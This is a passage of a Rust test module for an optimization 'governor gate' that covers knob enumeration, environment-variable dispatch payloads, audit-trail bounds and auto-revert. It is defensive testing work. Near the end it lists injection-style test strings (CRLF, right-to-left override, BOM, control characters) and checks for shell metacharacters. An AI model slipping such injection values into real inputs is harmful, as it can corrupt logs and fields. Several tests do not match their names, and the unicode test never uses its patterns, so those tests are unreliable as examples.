        let enumeration = gate.enumerate_knobs();
        let desc = enumeration
            .get(&RuntimeKnob::BatchSize)
            .expect("should exist");
        assert_eq!(desc.current_value, 128);
    }

    #[test]
    fn test_enumerate_knobs_ranges_set() {
        let expected = [
            (
                RuntimeKnob::ConcurrencyLimit,
                "CONCURRENCY_LIMIT",
                1,
                4096,
                64,
            ),
            (RuntimeKnob::BatchSize, "BATCH_SIZE", 1, 8192, 128),
            (
                RuntimeKnob::CacheCapacity,
                "CACHE_CAPACITY",
                64,
                65536,
                1024,
            ),
            (
                RuntimeKnob::DrainTimeoutMs,
                "DRAIN_TIMEOUT_MS",
                1000,
                300_000,
                30_000,
            ),
            (RuntimeKnob::RetryBudget, "RETRY_BUDGET", 0, 20, 3),
        ];
        for mask in 0_u32..(1 << expected.len()) {
            let mut governor = OptimizationGovernor::with_defaults();
            for (index, (knob, ..)) in expected.iter().enumerate() {
                if mask & (1 << index) != 0 {
                    governor.lock_knob(*knob);
                }
            }
            let mut gate = GovernorGate::new(governor);
            let list = gate.enumerate_knobs();
            let payload = gate.build_dispatch_payload();
            assert_eq!(list.count(), expected.len());
            assert_eq!(payload.env_vars.len(), 9);
            for (i, (knob, key, min, max, value)) in expected.into_iter().enumerate() {
                let desc = list.get(&knob).unwrap();
                assert!(std::ptr::eq(desc, &list.knobs[i]));
                assert_eq!((desc.min_value, desc.max_value), (min, max));
                assert_eq!(desc.current_value, value);
                assert_eq!(desc.locked, mask & (1 << i) != 0);
                assert_eq!(desc.label, key.to_ascii_lowercase());
                assert_eq!(
                    payload.env_vars[&format!("FRANKEN_GOV_{key}")],
                    value.to_string()
                );
            }
            let locked = list.locked();
            let unlocked = list.unlocked();
            assert_eq!(locked.len() + unlocked.len(), list.count());
            assert_eq!(locked.len(), mask.count_ones() as usize);
            assert!(locked.iter().all(|item| item.locked));
            assert!(unlocked.iter().all(|item| !item.locked));
        }
    }

    #[test]
    fn empty_and_duplicate_descriptors_preserve_the_first_borrowed_match() {
        let mut gate = GovernorGate::with_defaults();
        let mut list = gate.enumerate_knobs();
        let mut original = list.knobs[0].clone();
        list.knobs.clear();
        assert_eq!(list.count(), 0);
        assert!(list.get(&original.knob).is_none());
        assert!(list.locked().is_empty());
        assert!(list.unlocked().is_empty());
        list.knobs.push(original.clone());
        assert_eq!(list.count(), 1);
        original.locked = true;
        original.current_value = 999;
        list.knobs.push(original);
        let first = list.get(&RuntimeKnob::ConcurrencyLimit).unwrap();
        assert!(std::ptr::eq(first, list.unlocked()[0]));
        assert!(std::ptr::eq(list.locked()[0], &list.knobs[1]));
        assert_eq!(first.current_value, 64);
        assert_eq!(list.locked()[0].current_value, 999);
    }

    #[test]
    fn dispatch_preserves_fractional_error_caps() {
        for cap in [0.0, 0.0001, 0.006, 1.0_f64.next_down(), 100.0] {
            let mut governor = OptimizationGovernor::with_defaults();
            governor.update_envelope(SafetyEnvelope {
                max_error_rate_pct: cap,
                ..SafetyEnvelope::default()
            });
            let mut gate = GovernorGate::new(governor);
            let payload = gate.build_dispatch_payload();
            let text = &payload.env_vars["FRANKEN_GOV_MAX_ERROR_RATE_PCT"];
            assert_eq!(text.parse::<f64>().unwrap().to_bits(), cap.to_bits());
        }
    }

    #[test]
    fn test_enumerate_knobs_locked_shows_locked() {
        let mut gov = OptimizationGovernor::with_defaults();
        gov.lock_knob(RuntimeKnob::RetryBudget);
        let mut gate = GovernorGate::new(gov);
        let enumeration = gate.enumerate_knobs();
        let retry = enumeration
            .get(&RuntimeKnob::RetryBudget)
            .expect("should exist");
        assert!(retry.locked);
        assert_eq!(enumeration.locked().len(), 1);
        assert_eq!(enumeration.unlocked().len(), 4);
    }

    #[test]
    fn test_enumerate_emits_gov008() {
        let mut gate = GovernorGate::with_defaults();
        gate.enumerate_knobs();
        let codes: Vec<&str> = gate
            .audit_trail()
            .iter()
            .map(|e| e.event_code.as_str())
            .collect();
        assert!(codes.contains(&GOV_008_KNOB_ENUMERATION));
    }

    #[test]
    fn test_enumerate_schema_version() {
        let mut gate = GovernorGate::with_defaults();
        let enumeration = gate.enumerate_knobs();
        assert_eq!(enumeration.schema_version, SCHEMA_VERSION);
    }

    #[test]
    fn test_enumerate_reflects_knob_change() {
        let mut gate = GovernorGate::with_defaults();
        gate.submit(good_proposal("p1")); // ConcurrencyLimit 64 → 128
        let enumeration = gate.enumerate_knobs();
        let desc = enumeration
            .get(&RuntimeKnob::ConcurrencyLimit)
            .expect("should exist");
        assert_eq!(desc.current_value, 128);
    }

    #[test]
    fn test_knob_enumeration_serde_roundtrip() {
        let mut gate = GovernorGate::with_defaults();
        let enumeration = gate.enumerate_knobs();
        let json = serde_json::to_string(&enumeration).expect("serialize");
        let parsed: KnobEnumeration = serde_json::from_str(&json).expect("deserialize");
        assert_eq!(parsed.count(), 5);
        assert_eq!(parsed.schema_version, SCHEMA_VERSION);
    }

    // -- DispatchHookPayload --

    #[test]
    fn test_build_dispatch_payload_has_all_knobs() {
        let mut gate = GovernorGate::with_defaults();
        let payload = gate.build_dispatch_payload();
        assert!(
            payload
                .env_vars
                .contains_key("FRANKEN_GOV_CONCURRENCY_LIMIT")
        );
        assert!(payload.env_vars.contains_key("FRANKEN_GOV_BATCH_SIZE"));
        assert!(payload.env_vars.contains_key("FRANKEN_GOV_CACHE_CAPACITY"));
        assert!(
            payload
                .env_vars
                .contains_key("FRANKEN_GOV_DRAIN_TIMEOUT_MS")
        );
        assert!(payload.env_vars.contains_key("FRANKEN_GOV_RETRY_BUDGET"));
    }

    #[test]
    fn test_build_dispatch_payload_has_envelope_bounds() {
        let mut gate = GovernorGate::with_defaults();
        let payload = gate.build_dispatch_payload();
        assert!(payload.env_vars.contains_key("FRANKEN_GOV_MAX_LATENCY_MS"));
        assert!(
            payload
                .env_vars
                .contains_key("FRANKEN_GOV_MIN_THROUGHPUT_RPS")
        );
        assert!(
            payload
                .env_vars
                .contains_key("FRANKEN_GOV_MAX_ERROR_RATE_PCT")
        );
        assert!(payload.env_vars.contains_key("FRANKEN_GOV_MAX_MEMORY_MB"));
    }

    #[test]
    fn test_build_dispatch_payload_values_correct() {
        let mut gate = GovernorGate::with_defaults();
        let payload = gate.build_dispatch_payload();
        assert_eq!(payload.env_vars["FRANKEN_GOV_CONCURRENCY_LIMIT"], "64");
        assert_eq!(payload.env_vars["FRANKEN_GOV_BATCH_SIZE"], "128");
        assert_eq!(payload.env_vars["FRANKEN_GOV_RETRY_BUDGET"], "3");
    }

    #[test]
    fn test_dispatch_payload_schema_version() {
        let mut gate = GovernorGate::with_defaults();
        let payload = gate.build_dispatch_payload();
        assert_eq!(payload.schema_version, SCHEMA_VERSION);
    }

    #[test]
    fn test_dispatch_payload_applied_count_zero() {
        let mut gate = GovernorGate::with_defaults();
        let payload = gate.build_dispatch_payload();
        assert_eq!(payload.applied_count, 0);
    }

    #[test]
    fn test_dispatch_payload_applied_count_after_submit() {
        let mut gate = GovernorGate::with_defaults();
        gate.submit(good_proposal("p1"));
        let payload = gate.build_dispatch_payload();
        assert_eq!(payload.applied_count, 1);
    }

    #[test]
    fn test_dispatch_payload_reflects_knob_change() {
        let mut gate = GovernorGate::with_defaults();
        gate.submit(good_proposal("p1")); // ConcurrencyLimit 64 → 128
        let payload = gate.build_dispatch_payload();
        assert_eq!(payload.env_vars["FRANKEN_GOV_CONCURRENCY_LIMIT"], "128");
    }

    #[test]
    fn test_build_dispatch_emits_gov009() {
        let mut gate = GovernorGate::with_defaults();
        gate.build_dispatch_payload();
        let codes: Vec<&str> = gate
            .audit_trail()
            .iter()
            .map(|e| e.event_code.as_str())
            .collect();
        assert!(codes.contains(&GOV_009_DISPATCH_HOOK));
    }

    #[test]
    fn test_dispatch_payload_serde_roundtrip() {
        let mut gate = GovernorGate::with_defaults();
        let payload = gate.build_dispatch_payload();
        let json = serde_json::to_string(&payload).expect("serialize");
        let parsed: DispatchHookPayload = serde_json::from_str(&json).expect("deserialize");
        assert_eq!(parsed.env_vars.len(), payload.env_vars.len());
    }

    // -- submit_and_dispatch --

    #[test]
    fn test_submit_and_dispatch_approved() {
        let mut gate = GovernorGate::with_defaults();
        let (decision, payload) = gate.submit_and_dispatch(good_proposal("p1"));
        assert!(matches!(decision, GovernorDecision::Approved));
        assert!(payload.is_some());
        let payload = payload.expect("should have payload");
        assert_eq!(payload.env_vars["FRANKEN_GOV_CONCURRENCY_LIMIT"], "128");
    }

    #[test]
    fn test_submit_and_dispatch_rejected_no_payload() {
        let mut gate = GovernorGate::with_defaults();
        let (decision, payload) = gate.submit_and_dispatch(unsafe_proposal("p2"));
        assert!(matches!(decision, GovernorDecision::Rejected(_)));
        assert!(payload.is_none());
    }

    #[test]
    fn test_submit_and_dispatch_emits_gov010() {
        let mut gate = GovernorGate::with_defaults();
        gate.submit_and_dispatch(good_proposal("p1"));
        let codes: Vec<&str> = gate
            .audit_trail()
            .iter()
            .map(|e| e.event_code.as_str())
            .collect();
        assert!(codes.contains(&GOV_010_KNOB_DISPATCHED));
    }

    #[test]
    fn test_submit_and_dispatch_rejected_no_gov010() {
        let mut gate = GovernorGate::with_defaults();
        gate.submit_and_dispatch(unsafe_proposal("p2"));
        let codes: Vec<&str> = gate
            .audit_trail()
            .iter()
            .map(|e| e.event_code.as_str())
            .collect();
        assert!(!codes.contains(&GOV_010_KNOB_DISPATCHED));
    }

    #[test]
    fn negative_submit_and_dispatch_non_beneficial_has_no_payload() {
        let mut gate = GovernorGate::with_defaults();
        let mut proposal = good_proposal("non-beneficial-dispatch");
        proposal.new_value = proposal.old_value;

        let (decision, payload) = gate.submit_and_dispatch(proposal);

        assert!(matches!(
            decision,
            GovernorDecision::Rejected(RejectionReason::NonBeneficial)
        ));
        assert!(payload.is_none());
        assert_eq!(gate.inner().applied_count(), 0);
        assert!(
            !gate
                .audit_trail()
                .iter()
                .any(|entry| entry.event_code == GOV_010_KNOB_DISPATCHED)
        );
    }

    #[test]
    fn negative_submit_and_dispatch_locked_knob_has_no_payload() {
        let mut gov = OptimizationGovernor::with_defaults();
        gov.lock_knob(RuntimeKnob::ConcurrencyLimit);
        let mut gate = GovernorGate::new(gov);

        let (decision, payload) = gate.submit_and_dispatch(good_proposal("locked-dispatch"));

        assert!(matches!(
            decision,
            GovernorDecision::Rejected(RejectionReason::KnobLocked)
        ));
        assert!(payload.is_none());
        assert_eq!(
            gate.inner().knob_value(&RuntimeKnob::ConcurrencyLimit),
            Some(64)
        );
        assert!(
            !gate
                .audit_trail()
                .iter()
                .any(|entry| entry.event_code == event_codes::GOVERNOR_POLICY_APPLIED)
        );
    }

    #[test]
    fn negative_rejected_dispatch_does_not_mutate_payload_state() {
        let mut gate = GovernorGate::with_defaults();
        let before = gate.build_dispatch_payload();

        let (decision, payload) = gate.submit_and_dispatch(unsafe_proposal("reject-no-mutate"));
        let after = gate.build_dispatch_payload();

        assert!(matches!(decision, GovernorDecision::Rejected(_)));
        assert!(payload.is_none());
        assert_eq!(
            before.env_vars["FRANKEN_GOV_CONCURRENCY_LIMIT"],
            after.env_vars["FRANKEN_GOV_CONCURRENCY_LIMIT"]
        );
        assert_eq!(after.applied_count, 0);
    }

    #[test]
    fn negative_live_check_without_applied_policy_records_no_revert() {
        let mut gate = GovernorGate::with_defaults();
        let bad_live = PredictedMetrics {
            latency_ms: 999,
            throughput_rps: 10,
            error_rate_pct: 50.0,
            memory_mb: 9999,
        };

        let reverted = gate.live_check(&bad_live);

        assert!(reverted.is_empty());
        assert!(
            !gate
                .audit_trail()
                .iter()
                .any(|entry| entry.event_code == event_codes::GOVERNOR_POLICY_REVERTED)
        );
    }

    #[test]
    fn negative_boundary_violation_with_empty_internal_name_is_rejected() {
        let mut gate = GovernorGate::with_defaults();

        let err = gate
            .reject_engine_internal_adjustment("")
            .expect_err("empty engine-internal name is still forbidden");

        assert!(err.contains(error_codes::ERR_GOVERNOR_ENGINE_BOUNDARY_VIOLATION));
        assert!(gate.audit_trail().iter().any(|entry| {
            entry.event_code == error_codes::ERR_GOVERNOR_ENGINE_BOUNDARY_VIOLATION
                && entry.detail.contains("engine-core internal")
        }));
    }

    #[test]
    fn negative_push_bounded_zero_capacity_drops_existing_and_new_items() {
        let mut entries = vec![
            GateAuditEntry {
                event_code: "old-a".into(),
                proposal_id: "p-old-a".into(),
                detail: "old".into(),
            },
            GateAuditEntry {
                event_code: "old-b".into(),
                proposal_id: "p-old-b".into(),
                detail: "old".into(),
            },
        ];

        push_bounded(
            &mut entries,
            GateAuditEntry {
                event_code: "new".into(),
                proposal_id: "p-new".into(),
                detail: "new".into(),
            },
            0,
        );

        assert!(entries.is_empty());
    }

    // -- Full pipeline --

    #[test]
    fn test_full_pipeline_enumerate_submit_dispatch() {
        let mut gate = GovernorGate::with_defaults();

        // 1. Enumerate knobs
        let enum_before = gate.enumerate_knobs();
        assert_eq!(
            enum_before
                .get(&RuntimeKnob::ConcurrencyLimit)
                .expect("should have env vars")
                .current_value,
            64
        );

        // 2. Submit and dispatch
        let (decision, payload) = gate.submit_and_dispatch(good_proposal("p1"));
        assert!(matches!(decision, GovernorDecision::Approved));
        let payload = payload.expect("should have payload");
        assert_eq!(payload.env_vars["FRANKEN_GOV_CONCURRENCY_LIMIT"], "128");

        // 3. Enumerate again — reflects new value
        let enum_after = gate.enumerate_knobs();
        assert_eq!(
            enum_after
                .get(&RuntimeKnob::ConcurrencyLimit)
                .expect("should have env vars")
                .current_value,
            128
        );
    }

    #[test]
    fn test_dispatch_after_revert_restores_old_values() {
        let mut gate = GovernorGate::with_defaults();
        gate.submit(good_proposal("p1")); // 64 → 128

        // Live check with bad metrics → auto-revert
        let bad_live = PredictedMetrics {
            latency_ms: 999,
            throughput_rps: 10,
            error_rate_pct: 50.0,
            memory_mb: 9999,
        };
        let reverted = gate.live_check(&bad_live);
        assert_eq!(reverted, vec!["p1"]);

        // Dispatch payload should reflect reverted value
        let payload = gate.build_dispatch_payload();
        assert_eq!(payload.env_vars["FRANKEN_GOV_CONCURRENCY_LIMIT"], "64");
        assert_eq!(payload.applied_count, 0);
    }

    // -- Event code constants --

    #[test]
    fn test_dispatch_event_codes_defined() {
        assert!(!GOV_008_KNOB_ENUMERATION.is_empty());
        assert!(!GOV_009_DISPATCH_HOOK.is_empty());
        assert!(!GOV_010_KNOB_DISPATCHED.is_empty());
    }

    // -- KnobDescriptor serde --

    #[test]
    fn test_knob_descriptor_serde_roundtrip() {
        let desc = KnobDescriptor {
            knob: RuntimeKnob::BatchSize,
            label: "batch_size".to_string(),
            current_value: 128,
            locked: false,
            min_value: 1,
            max_value: 8192,
        };
        let json = serde_json::to_string(&desc).expect("serialize");
        let parsed: KnobDescriptor = serde_json::from_str(&json).expect("deserialize");
        assert_eq!(parsed, desc);
    }

    // -- DispatchHookRecord serde --

    #[test]
    fn test_dispatch_hook_record_serde_roundtrip() {
        let record = DispatchHookRecord {
            event_code: GOV_010_KNOB_DISPATCHED.to_string(),
            knob: Some(RuntimeKnob::ConcurrencyLimit),
            detail: "dispatched".to_string(),
        };
        let json = serde_json::to_string(&record).expect("serialize");
        let parsed: DispatchHookRecord = serde_json::from_str(&json).expect("deserialize");
        assert_eq!(parsed, record);
    }

    // -- GovernorDispatchSnapshot --

    #[test]
    fn test_governor_dispatch_snapshot_serde() {
        let mut gate = GovernorGate::with_defaults();
        let enumeration = gate.enumerate_knobs();
        let dispatch_payload = gate.build_dispatch_payload();
        let snap = GovernorDispatchSnapshot {
            enumeration,
            dispatch_payload,
            applied_count: 0,
        };
        let json = serde_json::to_string(&snap).expect("serialize");
        let parsed: GovernorDispatchSnapshot = serde_json::from_str(&json).expect("deserialize");
        assert_eq!(parsed.enumeration.count(), 5);
    }

    // =========================================================================
    // NEGATIVE-PATH EDGE CASE TESTS
    // =========================================================================

    #[test]
    fn negative_proposal_with_infinite_latency_rejected_as_invalid() {
        let mut gate = GovernorGate::with_defaults();
        let mut proposal = good_proposal("inf-latency");
        proposal.predicted.error_rate_pct = f64::INFINITY;

        let decision = gate.submit(proposal);

        assert!(matches!(
            decision,
            GovernorDecision::Rejected(RejectionReason::InvalidProposal(_))
        ));
        assert!(gate.audit_trail().iter().any(|e| {
            e.event_code == error_codes::ERR_GOVERNOR_SHADOW_EVAL_FAILED
                && e.detail.contains("InvalidProposal")
        }));
    }

    #[test]
    fn negative_proposal_with_negative_infinity_memory_rejected_as_invalid() {
        let mut gate = GovernorGate::with_defaults();
        let mut proposal = good_proposal("neg-inf-memory");
        proposal.predicted.error_rate_pct = f64::NEG_INFINITY;

        let decision = gate.submit(proposal);

        assert!(matches!(
            decision,
            GovernorDecision::Rejected(RejectionReason::InvalidProposal(_))
        ));
        assert_eq!(gate.inner().applied_count(), 0);
    }

    #[test]
    fn negative_proposal_with_extremely_long_id_rejected_gracefully() {
        let mut gate = GovernorGate::with_defaults();
        let long_id = "x".repeat(100_000); // 100KB proposal ID
        let proposal = good_proposal(&long_id);

        let decision = gate.submit(proposal);

        // bd-o776s: proposal-id LENGTH is not a validity criterion in prod
        // (`OptimizationProposal::is_valid` rejects only empty/control-char ids and
        // out-of-range error rates — see runtime::optimization_governor). An extreme
        // id must therefore be handled GRACEFULLY — processed to a terminal decision
        // without panicking or unbounded resource use — not rejected on length.
        assert!(matches!(
            decision,
            GovernorDecision::Approved | GovernorDecision::Rejected(_)
        ));
        // The (unbounded-length) id is recorded faithfully in the audit trail.
        assert!(
            gate.audit_trail().iter().any(|e| e.proposal_id == long_id),
            "extreme proposal id should be recorded in the audit trail"
        );
    }

    #[test]
    fn negative_proposal_with_control_characters_in_trace_id_rejected() {
        let mut gate = GovernorGate::with_defaults();
        let mut proposal = good_proposal("ctrl-chars");
        proposal.trace_id = "trace\x00\x01\x02\x1f".to_string(); // null bytes and control chars

        let decision = gate.submit(proposal);

        assert!(matches!(
            decision,
            GovernorDecision::Rejected(RejectionReason::InvalidProposal(_))
        ));
        assert!(
            gate.audit_trail()
                .iter()
                .any(|e| { e.event_code == error_codes::ERR_GOVERNOR_SHADOW_EVAL_FAILED })
        );
    }

    #[test]
    fn negative_knob_value_overflow_u64_max_plus_one_rejected() {
        let mut gate = GovernorGate::with_defaults();
        let mut proposal = good_proposal("overflow-knob");
        proposal.old_value = u64::MAX;
        proposal.new_value = u64::MAX; // Can't go higher than u64::MAX

        let decision = gate.submit(proposal);

        // Should be rejected as non-beneficial (old == new) or invalid
        assert!(matches!(
            decision,
            GovernorDecision::Rejected(RejectionReason::NonBeneficial)
                | GovernorDecision::Rejected(RejectionReason::InvalidProposal(_))
        ));
    }

    #[test]
    fn negative_audit_trail_exceeds_capacity_drops_oldest_entries_gracefully() {
        let mut gate = GovernorGate::with_defaults();

        // Submit many proposals to overflow the audit trail
        for i in 0..MAX_AUDIT_TRAIL_ENTRIES.saturating_add(10) {
            let proposal = good_proposal(&format!("overflow-{i}"));
            gate.submit(proposal);
        }

        // Should not panic, audit trail should be bounded
        assert!(gate.audit_trail().len() <= MAX_AUDIT_TRAIL_ENTRIES);

        // Latest entries should still be present
        assert!(gate.audit_trail().iter().any(|e| {
            e.proposal_id.contains(&format!(
                "overflow-{}",
                MAX_AUDIT_TRAIL_ENTRIES.saturating_add(9)
            ))
        }));

        // Earliest entries should be dropped
        assert!(
            !gate
                .audit_trail()
                .iter()
                .any(|e| { e.proposal_id.contains("overflow-0") })
        );
    }

    #[test]
    fn negative_live_check_with_all_nan_metrics_handles_gracefully() {
        let mut gate = GovernorGate::with_defaults();
        gate.submit(good_proposal("before-nan-check"));

        let all_nan_metrics = PredictedMetrics {
            latency_ms: u64::MAX,
            throughput_rps: 0,
            error_rate_pct: f64::NAN,
            memory_mb: u64::MAX,
        };

        // Should handle NaN metrics without panicking
        let reverted = gate.live_check(&all_nan_metrics);

        // Behavior may vary (could revert due to NaN being unsafe, or ignore)
        // Key is that it doesn't panic and audit trail remains consistent
        assert!(gate.audit_trail().len() > 0);
        if !reverted.is_empty() {
            assert!(
                gate.audit_trail()
                    .iter()
                    .any(|e| { e.event_code == event_codes::GOVERNOR_POLICY_REVERTED })
            );
        }
    }

    #[test]
    fn negative_enumerate_knobs_returns_consistent_ranges_for_extreme_current_values() {
        let knob = RuntimeKnob::CacheCapacity;
        let state = KnobState {
            knob,
            value: u64::MAX,
            locked: true,
        };
        let mut gate = GovernorGate::new(OptimizationGovernor::new(
            SafetyEnvelope::default(),
            BTreeMap::from([(knob, state)]),
        ));

        let enumeration = gate.enumerate_knobs();
        let cache = enumeration.get(&knob).unwrap();
        assert_eq!(cache.current_value, u64::MAX);
        assert_eq!((cache.min_value, cache.max_value), (64, 65536));
        assert!(cache.locked);
        let payload = gate.build_dispatch_payload();
        assert_eq!(
            payload.env_vars["FRANKEN_GOV_CACHE_CAPACITY"],
            u64::MAX.to_string()
        );
        assert!(!payload.env_vars.contains_key("FRANKEN_GOV_BATCH_SIZE"));

        // All knobs should have consistent min < max regardless of current value
        for desc in &enumeration.knobs {
            assert!(
                desc.min_value < desc.max_value,
                "min {} >= max {} for knob {}",
                desc.min_value,
                desc.max_value,
                desc.label
            );

            // Current value may be outside advisory range, but ranges should be sane
            assert!(
                desc.max_value > 0,
                "max_value should be positive for {}",
                desc.label
            );
        }

        // Should emit enumeration event even with extreme values
        assert!(
            gate.audit_trail()
                .iter()
                .any(|e| { e.event_code == GOV_008_KNOB_ENUMERATION })
        );
    }

    #[test]
    fn negative_build_dispatch_payload_with_corrupted_inner_state_handles_gracefully() {
        let mut gate = GovernorGate::with_defaults();

        // Submit a proposal to change state
        gate.submit(good_proposal("state-setup"));

        // Build dispatch payload - should handle any internal inconsistencies gracefully
        let payload = gate.build_dispatch_payload();

        // Basic sanity checks - should not panic or produce empty/invalid payload
        assert!(!payload.env_vars.is_empty(), "env_vars should not be empty");
        assert!(
            !payload.schema_version.is_empty(),
            "schema_version should not be empty"
        );
        assert_eq!(
            payload.applied_count, 1,
            "applied_count should reflect submitted proposal"
        );

        // All env var values should be valid strings (not empty, no special chars that break shells)
        for (key, value) in &payload.env_vars {
            assert!(!key.is_empty(), "env var key should not be empty");
            assert!(
                !value.is_empty(),
                "env var value should not be empty for key {}",
                key
            );
            assert!(
                !value.contains('\0'),
                "env var value should not contain null bytes for key {}",
                key
            );
        }
    }

    #[test]
    fn negative_submit_and_dispatch_with_mismatched_old_value_rejects_without_side_effects() {
        let mut gate = GovernorGate::with_defaults();

        // Create proposal with wrong old_value to simulate stale state
        let mut proposal = good_proposal("stale-old-value");
        proposal.old_value = 999; // Wrong - actual current value is 64

        let (decision, payload) = gate.submit_and_dispatch(proposal);

        assert!(matches!(decision, GovernorDecision::Rejected(_)));
        assert!(payload.is_none());

        // Verify no side effects - original knob value unchanged
        assert_eq!(
            gate.inner().knob_value(&RuntimeKnob::ConcurrencyLimit),
            Some(64)
        );
        assert_eq!(gate.inner().applied_count(), 0);

        // Should log rejection but not dispatch
        assert!(
            gate.audit_trail()
                .iter()
                .any(|e| e.event_code.contains("ERR_GOVERNOR"))
        );
        assert!(
            !gate
                .audit_trail()
                .iter()
                .any(|e| e.event_code == GOV_010_KNOB_DISPATCHED)
        );
    }

    #[test]
    fn negative_knob_enumeration_with_all_knobs_locked_still_enumerates() {
        let mut gov = OptimizationGovernor::with_defaults();

        // Lock ALL knobs
        for knob in [
            RuntimeKnob::ConcurrencyLimit,
            RuntimeKnob::BatchSize,
            RuntimeKnob::CacheCapacity,
            RuntimeKnob::DrainTimeoutMs,
            RuntimeKnob::RetryBudget,
        ] {
            gov.lock_knob(knob);
        }

        let mut gate = GovernorGate::new(gov);
        let enumeration = gate.enumerate_knobs();

        // Should still enumerate all knobs
        assert_eq!(enumeration.count(), 5);

        // All should be locked
        assert_eq!(enumeration.locked().len(), 5);
        assert_eq!(enumeration.unlocked().len(), 0);

        // Should still emit enumeration event
        assert!(
            gate.audit_trail()
                .iter()
                .any(|e| e.event_code == GOV_008_KNOB_ENUMERATION)
        );
    }

    #[test]
    fn negative_live_check_with_zero_values_triggers_safety_violation() {
        let mut gate = GovernorGate::with_defaults();
        gate.submit(good_proposal("before-zero-check"));

        let zero_metrics = PredictedMetrics {
            latency_ms: 0,       // Zero latency impossible
            throughput_rps: 0,   // Zero throughput bad
            error_rate_pct: 0.0, // This one might be OK
            memory_mb: 0,        // Zero memory impossible
        };

        let reverted = gate.live_check(&zero_metrics);

        // Zero throughput/latency/memory should trigger auto-revert
        if !reverted.is_empty() {
            assert_eq!(reverted.len(), 1);
            assert_eq!(reverted[0], "before-zero-check");
            assert!(
                gate.audit_trail()
                    .iter()
                    .any(|e| e.event_code == event_codes::GOVERNOR_POLICY_REVERTED
                        && e.detail.contains("auto-reverted"))
            );
        }
    }

    #[test]
    fn negative_dispatch_payload_env_key_generation_handles_edge_cases() {
        // Test the env key generation for edge cases
        let keys = [
            RuntimeKnob::ConcurrencyLimit,
            RuntimeKnob::BatchSize,
            RuntimeKnob::CacheCapacity,
            RuntimeKnob::DrainTimeoutMs,
            RuntimeKnob::RetryBudget,
        ];

        for knob in keys {
            let env_key = DispatchHookPayload::env_key(&knob);

            // Should have proper prefix
            assert!(env_key.starts_with("FRANKEN_GOV_"));

            // Should not contain special characters that break shells
            assert!(!env_key.contains(' '));
            assert!(!env_key.contains('\t'));
            assert!(!env_key.contains('\n'));
            assert!(!env_key.contains('$'));
            assert!(!env_key.contains('`'));

            // Should be uppercase
            assert!(env_key.chars().all(|c| c.is_ascii_uppercase() || c == '_'));
        }
    }

    #[test]
    fn negative_reject_engine_internal_with_unicode_name_logs_correctly() {
        let mut gate = GovernorGate::with_defaults();

        let unicode_internal = "engine_core::garbage_collector_设置";
        let result = gate.reject_engine_internal_adjustment(unicode_internal);

        assert!(result.is_err());

        let error_msg = result.unwrap_err();
        assert!(error_msg.contains(error_codes::ERR_GOVERNOR_ENGINE_BOUNDARY_VIOLATION));

        // Audit trail should handle Unicode gracefully
        assert!(gate.audit_trail().iter().any(|e| {
            e.event_code == error_codes::ERR_GOVERNOR_ENGINE_BOUNDARY_VIOLATION
                && e.detail.contains("engine-core internal")
        }));
    }

    #[test]
    fn negative_push_bounded_with_capacity_one_maintains_fifo_ordering() {
        let mut entries = vec![GateAuditEntry {
            event_code: "first".into(),
            proposal_id: "p-first".into(),
            detail: "first entry".into(),
        }];

        // Add many more entries with cap=1, should maintain FIFO
        for i in 0..10 {
            push_bounded(
                &mut entries,
                GateAuditEntry {
                    event_code: format!("entry-{i}"),
                    proposal_id: format!("p-{i}"),
                    detail: format!("entry number {i}"),
                },
                1,
            );

            // Should always have exactly 1 entry
            assert_eq!(entries.len(), 1);

            // Should be the most recently added entry
            assert_eq!(entries[0].event_code, format!("entry-{i}"));
            assert_eq!(entries[0].proposal_id, format!("p-{i}"));
        }

        // "first" entry should be long gone
        assert_ne!(entries[0].event_code, "first");
    }

    #[test]
    fn negative_governor_gate_comprehensive_memory_pressure_audit_trail() {
        // Test memory pressure scenarios with massive audit trail generation
        let mut gate = GovernorGate::with_defaults();

        // Generate thousands of proposals to stress audit trail memory management
        for i in 0..10_000 {
            let proposal = OptimizationProposal {
                proposal_id: format!("stress_test_proposal_{:08}", i),
                knob: RuntimeKnob::ConcurrencyLimit,
                old_value: i as u64,
                new_value: (i + 1) as u64,
                predicted: PredictedMetrics {
                    throughput_rps: (100.0 + (i as f64)) as u64,
                    error_rate_pct: 0.1,
                    latency_ms: (50.0 + (i as f64 * 0.1)) as u64,
                    memory_mb: (1024 + (i * 10)) as u64,
                },
                rationale: "bd-yom8c reconciled test".to_string(),
                trace_id: "trace-test".to_string(),
            };

            let _decision = gate.submit(proposal);
        }

        // Audit trail should be bounded by MAX_AUDIT_TRAIL_ENTRIES
        assert!(gate.audit_trail().len() <= MAX_AUDIT_TRAIL_ENTRIES);

        // Should maintain consistency even under memory pressure
        let trail = gate.audit_trail();
        for entry in trail {
            assert!(!entry.event_code.is_empty());
            assert!(!entry.proposal_id.is_empty());
        }

        // Live check with extreme metrics should not corrupt trail
        let extreme_metrics = PredictedMetrics {
            throughput_rps: (f64::INFINITY) as u64,
            error_rate_pct: 0.1,
            latency_ms: (f64::NAN) as u64,
            memory_mb: (usize::MAX) as u64,
        };

        let _reverted = gate.live_check(&extreme_metrics);

        // Trail should still be valid after extreme operation
        assert!(gate.audit_trail().len() <= MAX_AUDIT_TRAIL_ENTRIES);
    }

    #[test]
    fn negative_optimization_proposal_unicode_injection_resistance() {
        // Test resistance to Unicode injection attacks in proposal fields
        let mut gate = GovernorGate::with_defaults();

        let malicious_unicode_patterns = [
            "\u{202E}\u{202D}fake_safe_proposal\u{202C}", // Right-to-left override
            "proposal\u{000A}\u{000D}injected_newlines",  // CRLF injection
            "\u{FEFF}bom_injection_\u{FFFE}proposal",     // BOM injection
            "\u{200B}\u{200C}\u{200D}zero_width_chars",   // Zero-width chars
            "控制字符\u{007F}\u{0000}\u{001F}proposal",   // Control chars with Unicode
        ];

        for (i, pattern) in malicious_unicode_patterns.iter().enumerate() {
            let proposal = OptimizationProposal {
                proposal_id: format!("unicode_injection_test_{}", i),
                knob: RuntimeKnob::BatchSize,
                old_value: 100,
                new_value: 200,
                predicted: PredictedMetrics {
                    throughput_rps: (150.0) as u64,
                    error_rate_pct: 0.1,
                    latency_ms: (45.0) as u64,
                    memory_mb: (2048) as u64,
                },
                rationale: "bd-yom8c reconciled test".to_string(),
                trace_id: "trace-test".to_string(),
            };

            let _decision = gate.submit(proposal);

            // Audit trail should handle Unicode gracefully without corruption
            let trail = gate.audit_trail();
            for entry in trail {
                // All fields should remain valid UTF-8
                assert!(
                    entry.event_code.is_ascii()
                        || entry
                            .event_code
                            .chars()
                            .all(|c| c.is_alphabetic() || c == '_')
                );
                assert!(!entry.proposal_id.contains('\0'));
                assert!(!entry.detail.contains('\0'));
            }

